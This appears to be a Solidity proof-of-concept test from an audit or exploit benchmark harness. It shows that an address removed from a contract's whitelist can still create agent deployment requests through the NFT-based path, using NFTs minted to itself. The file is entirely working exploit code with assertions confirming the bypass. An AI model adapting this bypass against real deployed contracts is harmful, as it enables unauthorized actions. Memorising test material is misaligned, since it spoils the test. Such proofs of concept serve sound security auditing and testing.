// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L12_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xB0B);
    bytes32 constant PROJ1 = keccak256("proj1");
    bytes32 constant PROJ2 = keccak256("proj2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupNFT();
        _whitelistAndCreate();
        _removeAndBypass();
    }

    function _setupNFT() private {
        nft = new MockERC721();
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _whitelistAndCreate() private {
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        blueprint.setWhitelistAddresses(wl);

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(PROJ1, "proposal1", address(0), "server", 1);
    }

    function _removeAndBypass() private {
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker still whitelisted");

        bytes32 firstReq = blueprint.getLatestDeploymentRequestID(attacker);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJ2, "proposal2", address(0), "server", 2
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != firstReq,
            "bypass did not create new deployment request"
        );
        (,, bytes32[] memory ids) = blueprint.getProjectInfo(PROJ2);
        assertTrue(ids.length > 0, "project2 not created");
    }
}
